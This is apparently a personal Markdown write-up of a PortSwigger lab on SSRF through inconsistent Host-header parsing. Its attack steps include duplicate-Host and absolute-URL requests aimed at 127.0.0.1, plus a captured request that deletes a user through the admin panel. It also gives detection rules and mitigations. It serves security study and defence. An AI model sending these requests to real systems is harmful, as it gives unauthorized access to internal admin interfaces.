# SSRF via Flawed Request Parsing

## Reference

PortSwigger Lab:
[https://portswigger.net/web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing](https://portswigger.net/web-security/host-header/exploiting/lab-host-header-ssrf-via-flawed-request-parsing)

## Objective

- Exploit inconsistent request parsing between a front-end server (proxy) and a back-end server to gain access to an internal admin interface.

## Vulnerability Overview

- In this lab:

  - A front-end server processes incoming requests.

  - It forwards requests to a back-end server.

  - The two servers **interpret the same HTTP request differently**.

  - This discrepancy allows an attacker to smuggle a malicious `Host` value.

- This leads to **SSRF**, allowing access to internal resources.


## Root Cause

- The issue arises because:

  - The front-end uses one rule to determine routing.

  - The back-end parses headers differently.

  - The application fails to normalize ambiguous headers.

- Common causes include:

  - Duplicate `Host` headers

  - Whitespace tricks

  - Absolute URLs in request line

  - HTTP/1.0 vs HTTP/1.1 differences

  - Malformed but tolerated headers


## Exploitation Strategy

- The goal is to trick the backend into routing the request to an internal host such as:

```text
127.0.0.1
```

> While the frontend still considers the request valid.


## Exploitation Steps

### Step 1: Confirm Admin Is Restricted

```http
GET /admin HTTP/1.1
Host: vulnerable-website.com
```

> Response:

```text
403 Forbidden
```


### Step 2: Send Ambiguous Host Headers

- Try sending duplicate Host headers:

```http
GET /admin HTTP/1.1
Host: vulnerable-website.com
Host: 127.0.0.1
```

- Depending on parsing behavior:

  - Front-end uses first `Host`

  - Back-end uses second `Host`

If successful, response becomes:

```text
200 OK
```

Admin interface loads.


### Alternative Parsing Trick

Use absolute URL in request line:

```http
GET http://127.0.0.1/admin HTTP/1.1
Host: vulnerable-website.com
```

Some backends prioritize the absolute URL host over the Host header.


### Step 3: Access Internal Admin

Once you receive `200 OK`, you’ve successfully triggered SSRF.

Now:

* Use the admin panel
* Delete the required user
* Lab is solved


##  Impact

This vulnerability can allow:

* Access to internal admin panels
* Access to internal APIs
* Cloud metadata exposure
* Internal network enumeration
* Privilege escalation

In real-world scenarios, this can escalate to:

* AWS credential theft
* Database compromise
* Full internal network pivoting


## Detection

> [!warning]
> Two problems compound here. First, no default access-log format records the `Host` header at all — Apache's `combined` and nginx's `combined` log the path, never the host. Second, even when you *do* log it, each component logs **its own interpretation**, so the ambiguity that is the whole vulnerability is flattened out of the record before it is written.

* Start by logging the header on both tiers, plus the upstream the front-end actually chose:

```nginx
log_format parsing '$remote_addr [$time_local] "$request" $status '
                   'host="$http_host" upstream="$upstream_addr" '
                   'rid="$request_id"';
```

* **The detection is the disagreement itself.** Stamp a request ID at the front-end, log it on both sides, and diff the `Host` each tier recorded for the same request. When the front-end logs `vulnerable-website.com` and the back-end logs `127.0.0.1` for one request ID, you have caught the parsing split in the act. No single log can show you this — the correlation *is* the signal.

* **Alert on Host cardinality, not Host value.** A duplicate `Host` header is malformed by RFC and has no legitimate use; a request carrying two of them is an attack regardless of the values. Most log pipelines collapse repeated headers, so this rule has to live where raw headers are still visible: the WAF, the proxy's own header-count check, or a packet-level sensor.

* **Absolute-form request lines from external clients are essentially never legitimate.** `GET http://127.0.0.1/admin HTTP/1.1` is the other half of this technique, and it survives in the log because the request *target* is logged even when the Host is not — `$request` in nginx, `%r` in Apache. Grep the existing access log for a target beginning with `http://` or `https://`: origin-form is what browsers send to a reverse proxy, absolute-form is what forward proxies send, and the two should not be mixed on the same listener.

* **The egress angle catches what the parsing rules miss.** However the ambiguity is expressed, the outcome is the same: the front-end originates a connection to an internal address it has no business reaching. Watch `$upstream_addr` for RFC1918 or link-local destinations that are not configured backends, and watch flow logs on the front-end's own interface for first-seen internal peers. This fires on parsing tricks you have not thought of yet.

* **False-positive shape.** Some legacy HTTP clients, monitoring agents and chained forward proxies genuinely emit absolute-form targets, so scope that rule to the internet-facing listener. Duplicated `X-Forwarded-Host` is common and benign when several proxies sit in line — keep the duplicate-header rule pinned to `Host` specifically, or every multi-hop deployment will page you.

##  Mitigation

To prevent SSRF via parsing inconsistencies:

* Reject duplicate Host headers
* Normalize headers before routing
* Enforce strict RFC-compliant parsing
* Drop ambiguous or malformed requests
* Do not trust absolute URLs in request line
* Implement SSRF protections (block private IP ranges)


## Key Concept

> When two components disagree on how to interpret a request, attackers control the disagreement.

That disagreement becomes the exploit path.

```http
POST https://0a26006c03620f94814e308200120000.web-security-academy.net/admin/delete HTTP/2
Host: 192.0.2.87
Cookie: session=7wvzHjeDURwM7hbV59EQIdxPH6TOChaa; _lab=46%7cMCwCFClN7w2guhHzyTgK4Z4O67SE1lGaAhQ3Xa%2bggYZs1eMWqjuXnscsykKINwQKpgS2Ao8C3OinaQY9CjdfXFzlCz0PzPa0YgYPIiSyjcy5zwYxvToIy46zZ77DXAzkanTuhUdP5sJwOLRBIwBkXO%2bfyiEbNbSbo%2fyyvXBR5Oo0Sfw%3d
Sec-Ch-Ua: "Not_A Brand";v="99", "Chromium";v="142"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-GB,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 55


csrf=mFZxVvqW5JtkcNfQ4Y6BsRpsooQbJ1jg&username=carlos
```

## References

- [PortSwigger Web Security Academy — HTTP Host header attacks](https://portswigger.net/web-security/host-header)
- [PortSwigger Research — Practical HTTP Host header attacks](https://portswigger.net/research/practical-http-host-header-attacks)
- [RFC 9110 §7.2 — Host and `:authority`](https://www.rfc-editor.org/rfc/rfc9110.html#name-host-and-authority)
- [RFC 7239 — Forwarded HTTP Extension](https://www.rfc-editor.org/rfc/rfc7239.html)
- [CWE-644 — Improper Neutralization of HTTP Headers for Scripting Syntax](https://cwe.mitre.org/data/definitions/644.html)
- [RFC 9112 §3 — Request Line parsing](https://www.rfc-editor.org/rfc/rfc9112.html#name-request-line)
- [CWE-918 — Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html)

---

## Related
- [[HTTP-Host-Header-Attacks]] — parent host-header attack overview
- [[Server-Side-Request-Forgery]] — core SSRF technique
- [[Routing-Based-SSRF]] — sibling host-header SSRF
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — payloads and internal targets
